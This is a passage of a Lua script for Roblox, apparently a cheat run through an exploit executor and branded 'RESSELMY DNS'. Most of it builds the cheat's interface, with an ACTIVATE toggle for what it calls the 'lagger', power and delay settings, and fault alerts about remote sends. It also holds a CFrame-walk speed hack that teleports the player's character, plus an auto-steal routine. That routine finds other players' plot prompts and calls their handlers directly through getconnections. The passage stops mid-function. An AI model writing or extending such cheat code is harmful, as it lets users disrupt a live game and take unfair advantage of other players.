		else cancelSpring(sw) cancelSpring(knob) sw.BackgroundColor3 = swGoal.BackgroundColor3 knob.Position = knobGoal.Position knob.BackgroundColor3 = knobGoal.BackgroundColor3 end
	end
	local ready = false
	local function set(on, animate) state = on == true render(ready and animate ~= false) ready = true end
	set(state, false)
	local function flip() set(not state, true) if onClick then onClick(state) end end
	sw.MouseButton1Click:Connect(flip)
	hit.MouseButton1Click:Connect(flip)
	pressFeedback(sw, swScale, { hover = 1.06, press = 0.9, release = "bouncy" })
	return { set = set, row = row }
end

local function stepPill(parent, kind, layoutOrder)
	local b = make("TextButton", { Size = UDim2.new(1/4, -6, 1, 0), BackgroundColor3 = L.ctrl, Text = "", LayoutOrder = layoutOrder, ZIndex = 4, Parent = parent })
	surface(b, R_FIELD, L.ctrlHi, L.ctrl, L.hair, 0.4)
	mark(make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ZIndex = 6, Parent = b }), kind, 20, L.text, 6)
	pressFeedback(b, scaleOf(b), { hover = 1.05 })
	return b
end

local function button(parent, text, size, pos, layoutOrder, primary)
	local b = make("TextButton", { Size = size, Position = pos, LayoutOrder = layoutOrder, BackgroundColor3 = primary and L.accent or L.ctrl, Text = "", ZIndex = 4, Parent = parent })
	corner(b, R_FIELD)
	if primary then grad(b, L.accent, L.accentDeep, 90) stroke(b, L.hair, 1, 1)
	else surface(b, R_FIELD, L.ctrlHi, L.ctrl, L.hair, 0.4) end
	make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = text, TextColor3 = primary and L.knobOn or L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = b, _font = FONT.bold })
	pressFeedback(b, scaleOf(b), { hover = 1.02, press = 0.97 })
	return b
end

----------------------------------------------------------------------
-- 10 · ACTIVATE KEYBIND  (orders 3,4)
----------------------------------------------------------------------

sectionLabel("ACTIVATE KEYBIND", 3)
local keyRow = make("TextButton", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundColor3 = L.field, Text = "", LayoutOrder = 4, ZIndex = 3, Parent = body })
corner(keyRow, R_FIELD)
local keyRowSt = stroke(keyRow, L.fieldStroke, 0, 1)
pressFeedback(keyRow, scaleOf(keyRow), { hover = 1.01, press = 0.985 })
local keyVal = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "RightShift", TextColor3 = L.text, TextSize = 14, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 4, Parent = keyRow, _font = FONT.num })

----------------------------------------------------------------------
-- 11 · UI SCALE  (orders 5,6)
----------------------------------------------------------------------

sectionLabel("UI SCALE", 5)
local scaleRow = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 6, ZIndex = 3, Parent = body })
make("UIListLayout", { FillDirection = Enum.FillDirection.Horizontal, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 8), Parent = scaleRow })
local scaleMinus = stepPill(scaleRow, "minus", 1)
local scaleValFrame = make("Frame", { Size = UDim2.new(1/2, -6, 1, 0), BackgroundColor3 = L.field, LayoutOrder = 2, ZIndex = 4, Parent = scaleRow })
corner(scaleValFrame, R_FIELD)
stroke(scaleValFrame, L.fieldStroke, 0, 1)
local scaleValLbl = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "100%", TextColor3 = L.text, TextSize = 14, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 5, Parent = scaleValFrame, _font = FONT.num })
local scalePlus = stepPill(scaleRow, "plus", 3)

----------------------------------------------------------------------
-- 12 · AUTO SWITCH ON CARRY  (orders 7,8)
----------------------------------------------------------------------

local autoSectionLabel = sectionLabel("AUTO SWITCH ON CARRY", 7)
local autoContainer = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 8, ZIndex = 3, Parent = body })
local autoRowBox = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundColor3 = L.bg, BackgroundTransparency = 0.15, ZIndex = 3, Parent = autoContainer })
surface(autoRowBox, R_FIELD, L.bg2, L.bg, L.hair, 0.5)
make("UIPadding", { PaddingLeft = UDim.new(0, 10), PaddingRight = UDim.new(0, 10), Parent = autoRowBox })
local autoToggle   -- forward (switch)
local carryRow = make("Frame", { Position = UDim2.new(0, 0, 0, 44), Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, Visible = false, ZIndex = 3, Parent = autoContainer })
local carryDelayPill = fieldWell(carryRow, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0, 0, 0, 0), placeholder = "carry delay", unit = "S", unitW = 14, textSize = 13, mono = true })
local carryPowerPill = fieldWell(carryRow, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0.5, 4, 0, 0), placeholder = "carry size", unit = "M", unitW = 14, textSize = 13, mono = true })
local carryBox, carryPowerBox = carryDelayPill.box, carryPowerPill.box

----------------------------------------------------------------------
-- 13 · AUTOMATION  (orders 9,10) — CFrame walk only
----------------------------------------------------------------------

sectionLabel("AUTOMATION", 9)
local autoMationBox = make("Frame", { Size = UDim2.new(1, 0, 0, 68), BackgroundColor3 = L.bg, BackgroundTransparency = 0.15, LayoutOrder = 10, ZIndex = 3, Parent = body })
surface(autoMationBox, R_FIELD, L.bg2, L.bg, L.hair, 0.5)
make("UIPadding", { PaddingLeft = UDim.new(0, 10), PaddingRight = UDim.new(0, 10), Parent = autoMationBox })
local walkToggle   -- forward

----------------------------------------------------------------------
-- 14 · POWER / DELAY  (orders 11,12) — moved here, before ACTIVATE
----------------------------------------------------------------------

sectionLabel("POWER  /  DELAY", 11)
local verContainer = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 12, ZIndex = 3, Parent = body })
local powerPill = fieldWell(verContainer, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0, 0, 0, 0), placeholder = "power", unit = "M", unitW = 14, mono = true })
local delayPill = fieldWell(verContainer, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0.5, 4, 0, 0), placeholder = "delay", unit = "S", unitW = 14, mono = true })
local powerBox, customBox = powerPill.box, delayPill.box
local miniLogo, miniLogoLabel  -- forward

local function parseDelay(s, fallback)
	local v = tonumber(s)
	if not v then return fallback, false end
	return math.clamp(v, DELAY_MIN, DELAY_MAX), true
end
local function parsePowerM(s, fallback)
	local m = tonumber((tostring(s):gsub("%s*[Mm]$", "")))
	if not m or m <= 0 then return fallback, false end
	return math.clamp(math.floor(m * 1000000 + 0.5), POWER_MIN, POWER_MAX), true
end
local function updateVersionUI() if miniLogoLabel then miniLogoLabel.Text = Engine.carry and "C" or "DNS" end end
local function applyActive()
	if Engine.carry then Engine.delay, Engine.power = Engine.carryDelay, Engine.carryPower
	else Engine.delay, Engine.power = Engine.custom, Engine.customPower end
	updateVersionUI()
end

----------------------------------------------------------------------
-- 15 · ACTIVATE (the one signature button)  (order 20)
----------------------------------------------------------------------

local actGroup = make("Frame", { Size = UDim2.new(1, 0, 0, TOGGLE_H), BackgroundTransparency = 1, LayoutOrder = 20, ZIndex = 3, Parent = body })
local actGlow = make("Frame", { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 0, 0.5, 0), Size = UDim2.fromScale(1, 1), BackgroundColor3 = L.good, BackgroundTransparency = 1, ZIndex = 3, Parent = actGroup })
corner(actGlow, R_CTRL)
local toggle = make("TextButton", { Size = UDim2.new(1, 0, 1, 0), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = actGroup })
corner(toggle, R_CTRL)
local toggleGrad = grad(toggle, L.ctrlHi, L.ctrl, 90)
local toggleSt = stroke(toggle, L.hair, 0.35, 1.2)
local toggleLabel = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "ACTIVATE", TextColor3 = L.text, TextSize = 16, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 5, Parent = toggle, _font = FONT.heavy })
pressFeedback(toggle, scaleOf(toggle), { hover = 1.02, press = 0.97 })

----------------------------------------------------------------------
-- 16 · mini bar
----------------------------------------------------------------------

local miniBar = make("Frame", { Name = "MiniBar", Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Visible = false, ZIndex = 2, Parent = card })
-- closed GUI: RESSELMY DNS logo (click it to open the full GUI) + big ACTIVATE button
do
	miniLogo = make("TextButton", { AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.new(0.5, 0, 0, 6), Size = UDim2.new(0, 150, 0, 50), BackgroundTransparency = 1, Text = "", ZIndex = 4, Parent = miniBar })
	make("ImageLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Image = MINI.logo, ScaleType = Enum.ScaleType.Fit, Visible = (MINI.logo ~= ""), Active = false, ZIndex = 5, Parent = miniLogo })
	miniLogoLabel = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "DNS", TextColor3 = L.white, TextSize = 30, Visible = (MINI.logo == ""), ZIndex = 5, Parent = miniLogo, _font = FONT.display })
end
do -- L chip: lock / unlock (locked = window can't be dragged and the logo won't open the menu)
	local lockBtn = make("TextButton", { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, 252, 0, 31), Size = UDim2.new(0, 30, 0, 30), BackgroundColor3 = MINI.dark, BackgroundTransparency = 0.2, Text = "", ZIndex = 4, Parent = miniBar })
	corner(lockBtn, 10)
	local lockSt = stroke(lockBtn, MINI.edge, 0, 1.5)
	local lockLbl = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "L", TextColor3 = L.white, TextSize = 16, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 5, Parent = lockBtn, _font = FONT.heavy })
	local lockSc = scaleOf(lockBtn)
	pressFeedback(lockBtn, lockSc, { hover = 1.08 })
	lockBtn.MouseButton1Click:Connect(function()
		MINI.locked = not MINI.locked
		spring(lockBtn, "snappy", { BackgroundColor3 = MINI.locked and L.accent or MINI.dark })
		lockBtn.BackgroundTransparency = MINI.locked and 0 or 0.2
		lockLbl.Text = MINI.locked and "L" or "L"
		lockLbl.TextColor3 = MINI.locked and L.white or L.textDim
		strokeTo(lockSt, MINI.locked and L.accent or MINI.edge, 0, "snappy")
		toast("info", "L", MINI.locked and "Locked" or "Unlocked", { key = "lock" })
	end)
	lockLbl.TextColor3 = L.textDim
end
local miniBtn = make("TextButton", { Position = UDim2.new(0, 16, 0, 64), Size = UDim2.new(0, 268, 0, 80), BackgroundColor3 = MINI.dark, BackgroundTransparency = 0.2, Text = "", ZIndex = 3, Parent = miniBar })
corner(miniBtn, 16)
local miniGrad = grad(miniBtn, L.white, L.white, 90)
miniBtn.BackgroundColor3 = MINI.dark
local miniSt = stroke(miniBtn, MINI.edge, 0, 1.5)
local miniLabel = make("TextLabel", { Position = UDim2.new(0, 0, 0, 0), Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "ACTIVATE", TextColor3 = L.white, TextSize = 26, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 4, Parent = miniBtn, _font = FONT.heavy })
local miniDot = make("Frame", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -14, 0.5, 0), Size = UDim2.new(0, 9, 0, 9), BackgroundColor3 = L.off, BackgroundTransparency = 1, Visible = false, ZIndex = 4, Parent = miniBtn })
corner(miniDot, R_FULL)
pressFeedback(miniBtn, scaleOf(miniBtn), { hover = 1.02, press = 0.97 })

----------------------------------------------------------------------
-- 17 · sizing (height from live content, so it never clips)
----------------------------------------------------------------------

local minimized = false
local function expandedHeight()
	local content = bodyLayout.AbsoluteContentSize.Y
	local s = guiScale > 0 and guiScale or 1
	content = content / s                       -- AbsoluteContentSize is post-UIScale
	return HEADER_H + 2 + PADDING + math.ceil(content)
end
local function syncHeight(animated)
	if minimized then return end
	local goal = UDim2.new(0, CARD_W, 0, expandedHeight())
	if animated then spring(card, "gentle", { Size = goal }) else card.Size = goal end
end
bodyLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
	if not minimized then card.Size = UDim2.new(0, CARD_W, 0, expandedHeight()) end
end)

local function setMinimized(state)
	if state == minimized then return end
	minimized = state
	header.Visible = not state
	body.Visible = not state
	miniBar.Visible = state
	if state then spring(card, "gentle", { Size = UDim2.new(0, MINI_W, 0, MINI_H) })
	else spring(card, "gentle", { Size = UDim2.new(0, CARD_W, 0, expandedHeight()) }) end
end

----------------------------------------------------------------------
-- 18 · persistence (settings + window position)
----------------------------------------------------------------------

local cardOffset = Vector2.new(0, 0)
local suppressSaveToast = true

local function saveSettings()
	local wrote = false
	pcall(function()
		if type(writefile) ~= "function" then return end
		writefile(SAVE_PATH, HttpService:JSONEncode({
			custom = Engine.custom, customPower = Engine.customPower, carryDelay = Engine.carryDelay, carryPower = Engine.carryPower,
			scale = guiScale, auto = Engine.autoCarry and true or false, streamer = Engine.streamer and true or false,
			cframeWalk = Engine.cframeWalk and true or false, autoSteal = Engine.autoSteal and true or false, activate = keybinds.activate.Name,
			cardX = cardOffset.X, cardY = cardOffset.Y,
		}))
		wrote = true
	end)
	if suppressSaveToast then return end
	if wrote then toast("ok", "✓", "Saved!", { key = "save" }) else toast("warn", "!", "Not saved · no file access", { key = "save" }) end
end
local function loadSettings()
	local data = nil
	pcall(function()
		if type(isfile) == "function" and type(readfile) == "function" and isfile(SAVE_PATH) then data = HttpService:JSONDecode(readfile(SAVE_PATH)) end
	end)
	return data
end

local function setScale(s)
	s = math.clamp(math.floor(s * 100 + 0.5) / 100, 0.5, 2.0)
	guiScale = s
	uiScale.Scale = s
	toastScale.Scale = s
	scaleValLbl.Text = string.format("%d%%", math.floor(s * 100 + 0.5))
	syncHeight(false)
	saveSettings()
end
scaleMinus.MouseButton1Click:Connect(function() setScale(guiScale - 0.1) end)
scalePlus.MouseButton1Click:Connect(function() setScale(guiScale + 0.1) end)

----------------------------------------------------------------------
-- 19 · active state + fault surface  (green = live, red = fault)
----------------------------------------------------------------------

local faulted, faultToast = false, nil
local function paintToggles()
	local label = faulted and "FAULT" or (Engine.running and "DESACTIVATE" or "ACTIVATE")
	toggleLabel.Text = label miniLabel.Text = label
	if faulted then
		actGlow.BackgroundColor3 = L.bad spring(actGlow, "gentle", { BackgroundTransparency = 0.76 })
		toggleGrad.Color = ColorSequence.new(L.bad, L.badDeep) miniGrad.Color = toggleGrad.Color
		spring(toggle, "snappy", { BackgroundColor3 = L.bad }) spring(miniBtn, "snappy", { BackgroundColor3 = L.bad })
		strokeTo(toggleSt, L.bad, 0, "snappy") strokeTo(miniSt, L.bad, 0, "snappy")
		spring(toggleLabel, "snappy", { TextColor3 = L.white }) spring(miniLabel, "snappy", { TextColor3 = L.white }) spring(miniDot, "snappy", { BackgroundColor3 = L.white })
	elseif Engine.running then
		actGlow.BackgroundColor3 = L.good spring(actGlow, "gentle", { BackgroundTransparency = 0.72 })
		toggleGrad.Color = ColorSequence.new(L.good, L.goodDeep) miniGrad.Color = toggleGrad.Color
		spring(toggle, "snappy", { BackgroundColor3 = L.good }) spring(miniBtn, "snappy", { BackgroundColor3 = L.good })
		strokeTo(toggleSt, L.good, 0, "snappy") strokeTo(miniSt, L.good, 0, "snappy")
		spring(toggleLabel, "snappy", { TextColor3 = L.knobOn }) spring(miniLabel, "snappy", { TextColor3 = L.knobOn }) spring(miniDot, "snappy", { BackgroundColor3 = L.knobOn })
	else
		spring(actGlow, "gentle", { BackgroundTransparency = 1 })
		toggleGrad.Color = ColorSequence.new(L.white, L.white) miniGrad.Color = toggleGrad.Color
		spring(toggle, "snappy", { BackgroundColor3 = L.white }) spring(miniBtn, "snappy", { BackgroundColor3 = MINI.dark })
		strokeTo(toggleSt, L.hair, 0.35, "snappy") strokeTo(miniSt, MINI.edge, 0, "snappy")
		spring(toggleLabel, "snappy", { TextColor3 = L.black }) spring(miniLabel, "snappy", { TextColor3 = L.white }) spring(miniDot, "snappy", { BackgroundColor3 = L.off })
	end
end
local function setEnabled(on)
	if on == Engine.running then return end
	if on then Engine.start() else Engine.stop() end
	paintToggles()
	if on then actGlow.Size = UDim2.fromScale(1, 1) spring(actGlow, "bouncy", { Size = UDim2.new(1, 12, 1, 12) }) end
end

task.spawn(function()
	local lastSeen, resolvingToast = nil, nil
	while screenGui and screenGui.Parent do
		local err = Engine.lastError or ENV.__resselmy_fault
		if type(err) ~= "string" or err == "" then err = nil end
		if err ~= lastSeen then
			lastSeen = err faulted = (err ~= nil)
			if faultToast then closeToast(faultToast) faultToast = nil end
			if err then faultToast = toast("alarm", "!", "Send failed · " .. err, { key = "fault", dwell = false }) else toast("ok", "✓", "Recovered", { key = "fault-clear" }) end
			paintToggles()
		end
		if Engine.resolving and not resolvingToast then resolvingToast = toast("info", "~", "Resolving remote…", { key = "resolve", dwell = false })
		elseif not Engine.resolving and resolvingToast then closeToast(resolvingToast) resolvingToast = nil end
		task.wait(0.15)
	end
end)

----------------------------------------------------------------------
-- 20 · value wiring
----------------------------------------------------------------------

customBox.FocusLost:Connect(function()
	local v, ok = parseDelay(customBox.Text, Engine.custom)
	Engine.custom = v customBox.Text = string.format("%g", Engine.custom) applyActive()
	if ok then saveSettings() else toast("warn", "!", "Delay unchanged · not a number", { key = "parse" }) end
end)
powerBox.FocusLost:Connect(function()
	local v, ok = parsePowerM(powerBox.Text, Engine.customPower)
	Engine.customPower = v powerBox.Text = string.format("%g", Engine.customPower / 1000000) applyActive()
	if ok then saveSettings() else toast("warn", "!", "Power unchanged · not a number", { key = "parse" }) end
end)

toggle.MouseButton1Click:Connect(function() setEnabled(not Engine.running) end)
miniBtn.MouseButton1Click:Connect(function() setEnabled(not Engine.running) end)
minBtn.MouseButton1Click:Connect(function() setMinimized(true) end)
do
	local downPos, moved = nil, false
	local function isPtr(i) return i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch end
	miniLogo.InputBegan:Connect(function(i) if isPtr(i) then downPos, moved = i.Position, false end end)
	UserInputService.InputChanged:Connect(function(i)
		if downPos and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) and (i.Position - downPos).Magnitude > 6 then moved = true end
	end)
	UserInputService.InputEnded:Connect(function(i) if isPtr(i) and downPos then task.defer(function() downPos = nil end) end end)
	miniLogo.MouseButton1Click:Connect(function() if not moved and not MINI.locked then setMinimized(false) end end)
end
keyRow.MouseButton1Click:Connect(function() capturing = "activate" toast("info", "~", "Press a key · Esc cancels", { key = "bind" }) keyVal.Text = "PRESS KEY" keyVal.TextColor3 = L.info strokeTo(keyRowSt, L.info, 0, "snappy") end)

----------------------------------------------------------------------
-- 20b · life (visual only): pulsing red border, breathing logo
----------------------------------------------------------------------

do
	local cardStroke = card:FindFirstChildOfClass("UIStroke")
	local logoScales = {}
	for _, b in ipairs({ minBtn, miniLogo }) do logoScales[#logoScales + 1] = scaleOf(b, 1) end
	local conn
	conn = RunService.Heartbeat:Connect(function()
		if not screenGui.Parent then conn:Disconnect() return end
		local t = os.clock()
		local k = (math.sin(t * 2.2) + 1) / 2
		if cardStroke then
			cardStroke.Color = L.accentDeep:Lerp(L.accent, k)
			cardStroke.Thickness = 1.6 + 1.2 * k
			cardStroke.Transparency = 0
		end
		local s = 1 + 0.045 * math.sin(t * 2.6)
		for _, sc in ipairs(logoScales) do sc.Scale = s end
	end)
end

----------------------------------------------------------------------
-- 21 · drag (card + position persistence)
----------------------------------------------------------------------

do
	local dragging, dragStart, startPos = false, nil, nil
	local function beginDrag(input) if MINI.locked then return end dragging, dragStart, startPos = true, input.Position, card.Position end
	header.InputBegan:Connect(function(i) if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then beginDrag(i) end end)
	miniLogo.InputBegan:Connect(function(i) if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then beginDrag(i) end end)
	UserInputService.InputChanged:Connect(function(i)
		if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - dragStart
			card.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
		end
	end)
	UserInputService.InputEnded:Connect(function(i)
		if (i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch) and dragging then
			dragging = false cardOffset = Vector2.new(card.Position.X.Offset, card.Position.Y.Offset) saveSettings()
		end
	end)
end

----------------------------------------------------------------------
-- 22 · keybind capture (Esc cancels)
----------------------------------------------------------------------

local function refreshKey()
	if capturing then keyVal.Text = "PRESS KEY" keyVal.TextColor3 = L.info strokeTo(keyRowSt, L.info, 0, "snappy")
	else keyVal.Text = keybinds.activate.Name keyVal.TextColor3 = L.text strokeTo(keyRowSt, L.fieldStroke, 0, "snappy") end
end
local function isKeyOrGamepad(i)
	return i.UserInputType == Enum.UserInputType.Keyboard
		or i.UserInputType == Enum.UserInputType.Gamepad1 or i.UserInputType == Enum.UserInputType.Gamepad2
		or i.UserInputType == Enum.UserInputType.Gamepad3 or i.UserInputType == Enum.UserInputType.Gamepad4
end
UserInputService.InputBegan:Connect(function(input, processed)
	if not isKeyOrGamepad(input) then return end
	if capturing then
		if input.KeyCode == Enum.KeyCode.Escape then
			capturing = nil refreshKey() closeByKey("bind") toast("info", "~", "Bind cancelled", { key = "bound" })
			return
		end
		if input.KeyCode ~= Enum.KeyCode.Unknown then
			keybinds.activate = input.KeyCode capturing = nil refreshKey() closeByKey("bind")
			toast("ok", "✓", "Bound to " .. keybinds.activate.Name, { key = "bound" }) saveSettings()
		end
		return
	end
	if processed and input.UserInputType == Enum.UserInputType.Keyboard then return end
	if input.KeyCode == keybinds.activate then setEnabled(not Engine.running) end
end)

----------------------------------------------------------------------
-- 23 · AUTO SWITCH ON CARRY logic
----------------------------------------------------------------------

local function paintAuto()
	if autoToggle then autoToggle.set(Engine.autoCarry, true) end
	carryRow.Visible = Engine.autoCarry
	autoContainer.Size = UDim2.new(1, 0, 0, Engine.autoCarry and (ROW_H + 8 + ROW_H) or ROW_H)
	syncHeight(true)
end
local function applyCarry()
	local want = Engine.autoCarry and stealingNow()
	if want ~= Engine.carry then Engine.carry = want applyActive() end
end
local function setAuto(on) Engine.autoCarry = on paintAuto() applyCarry() saveSettings() end
if LocalPlayer then LocalPlayer:GetAttributeChangedSignal("Stealing"):Connect(applyCarry) end
autoToggle = switchRow(autoRowBox, 0, "Switch automatically", Engine.autoCarry, setAuto)

carryBox.FocusLost:Connect(function()
	local v, ok = parseDelay(carryBox.Text, Engine.carryDelay)
	Engine.carryDelay = v carryBox.Text = string.format("%g", Engine.carryDelay) if Engine.carry then applyActive() end
	if ok then saveSettings() else toast("warn", "!", "Carry delay unchanged", { key = "parse" }) end
end)
carryPowerBox.FocusLost:Connect(function()
	local v, ok = parsePowerM(carryPowerBox.Text, Engine.carryPower)
	Engine.carryPower = v carryPowerBox.Text = string.format("%g", Engine.carryPower / 1000000) if Engine.carry then applyActive() end
	if ok then saveSettings() else toast("warn", "!", "Carry size unchanged", { key = "parse" }) end
end)

----------------------------------------------------------------------
-- 24 · CFrame walk — 7 studs / 0.1s along MOVE direction,
--      only while you are moving AND the lagger (DNS) is active.
----------------------------------------------------------------------

task.spawn(function()
	while screenGui and screenGui.Parent do
		if not Engine.cframeWalk then task.wait(0.1) continue end
		if not Engine.running then task.wait(0.1) continue end   -- only active while DNS is on
		local hum, root = charParts()
		if hum and root then
			local md = hum.MoveDirection
			if md.Magnitude > 0.1 then                           -- only moves if you move
				pcall(function() root.CFrame = root.CFrame + md.Unit * (Engine.carry and WALK_CARRY_STUDS or WALK_STUDS) end)
			end
		end
		task.wait(WALK_DELAY)
	end
end)
local function setCframeWalk(on)
	Engine.cframeWalk = on
	if on then toast("ok", "✓", Engine.running and "CFrame walk on" or "CFrame walk on · needs DNS", { key = "walk" })
	else toast("info", "~", "CFrame walk off", { key = "walk" }) end
	saveSettings()
end
walkToggle = switchRow(autoMationBox, 0, "CFrame walk", Engine.cframeWalk, setCframeWalk)

----------------------------------------------------------------------
-- 24b · AUTO STEAL (engine from AutoSteal_resselmy, runs without its own GUI)
----------------------------------------------------------------------

local autoStealToggle
local setAutoSteal
do
	local RS = game:GetService("RunService")
	local RepStorage = game:GetService("ReplicatedStorage")
	local LP = Players.LocalPlayer
	local Steal = { Enabled = false, Radius = 61, TriggerRadius = 14, Duration = 1.3, Mode = "NX1", Data = {} }
	local isStealing = false
	local stopTime, stopRadius = 0.96, 9
	local stealConn = nil

	-- floating long rounded bar (progress + percentage only). Draggable, can be pushed past the screen edge.
	local gauge = make("TextButton", { Name = "AutoStealBar", AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.new(0.5, 0, 0, 110), Size = UDim2.new(0, 260, 0, 36), BackgroundColor3 = L.card, BackgroundTransparency = 0.1, Text = "", AutoButtonColor = false, ClipsDescendants = true, Visible = false, ZIndex = 300, Parent = screenGui })
	corner(gauge, 12)
	stroke(gauge, L.accent, 0, 2)
	local fill = make("Frame", { Size = UDim2.new(0, 0, 1, 0), BackgroundColor3 = L.accent, BackgroundTransparency = 0.2, ZIndex = 301, Parent = gauge })
	local pct = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "0%", TextColor3 = L.white, TextSize = 18, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 303, Parent = gauge, _font = FONT.heavy })
	local function setProg(p)
		fill.Size = UDim2.new(p, 0, 1, 0)
		pct.Text = math.floor(p * 100) .. "%"
	end
	do -- drag (no clamping: it may leave the screen)
		local dragging, dragStart, startPos = false, nil, nil
		gauge.InputBegan:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				dragging, dragStart, startPos = true, i.Position, gauge.Position
			end
		end)
		UserInputService.InputChanged:Connect(function(i)
			if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
				local d = i.Position - dragStart
				gauge.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
			end
		end)
		UserInputService.InputEnded:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then dragging = false end
		end)
	end

	local function isMyPlot(name)
		local plot = workspace:FindFirstChild("Plots") and workspace.Plots:FindFirstChild(name)
		if not plot then return false end
		local sign = plot:FindFirstChild("PlotSign")
		local yb = sign and sign:FindFirstChild("YourBase")
		return yb and yb:IsA("BillboardGui") and yb.Enabled
	end

	local function findNearest()
		local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
		if not root then return end
		local plots = workspace:FindFirstChild("Plots")
		if not plots then return end
		local best, bestDist, bestName = nil, math.huge, nil
		for _, plot in ipairs(plots:GetChildren()) do
			if isMyPlot(plot.Name) then continue end
			local pods = plot:FindFirstChild("AnimalPodiums")
			if not pods then continue end
			for _, pod in ipairs(pods:GetChildren()) do
				pcall(function()
					local spawn = pod.Base and pod.Base:FindFirstChild("Spawn")
					if spawn then
						local dist = (spawn.Position - root.Position).Magnitude
						if dist < bestDist and dist <= Steal.TriggerRadius then
							local att = spawn:FindFirstChild("PromptAttachment")
							if att then
								for _, c in ipairs(att:GetChildren()) do
									if c:IsA("ProximityPrompt") and c.ActionText and c.ActionText:find("Steal") then
										best, bestDist, bestName = c, dist, pod.Name
										break
									end
								end
							end
						end
					end
				end)
			end
		end
		return best, bestName
	end

	local doSteal
	doSteal = function(prompt, name)
		if isStealing then return end
		if not Steal.Data[prompt] then
			Steal.Data[prompt] = { hold = {}, trigger = {}, ready = true }
			pcall(function()
				if getconnections then
					for _, c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
						if c.Function then table.insert(Steal.Data[prompt].hold, c.Function) end
					end
					for _, c in ipairs(getconnections(prompt.Triggered)) do
						if c.Function then table.insert(Steal.Data[prompt].trigger, c.Function) end
					end
				end
			end)
		end
		local data = Steal.Data[prompt]
		if not data.ready then return end
		data.ready = false
		isStealing = true

		task.spawn(function()
			for _, f in ipairs(data.hold) do task.spawn(f) end
			local start = tick()
			local stopAt = Steal.Mode == "NX2" and 0.80 or 0.90
			local fired = false

			while isStealing and Steal.Enabled do
				local el = tick() - start
				if el >= stopTime then break end
				setProg(math.clamp(el / Steal.Duration, 0, 1))
				if not prompt.Parent then break end
				local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
				if hrp and (hrp.Position - prompt.Parent.Parent.Position).Magnitude > Steal.Radius then break end
				task.wait()
			end

			setProg(stopAt)
			local t2 = tick()
			while isStealing and Steal.Enabled do
				if tick() - t2 > 2.2 then
					data.ready = true
					isStealing = false
					setProg(0)
					local np, nn = findNearest()
					if np then doSteal(np, nn) end
					return
				end
				if not prompt.Parent then break end
				local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
				if hrp then
					local d = (hrp.Position - prompt.Parent.Parent.Position).Magnitude
					if d <= stopRadius then break end
					if d > Steal.Radius then
						data.ready = true
						isStealing = false
						setProg(0)
						return
					end
				end
				task.wait()
			end

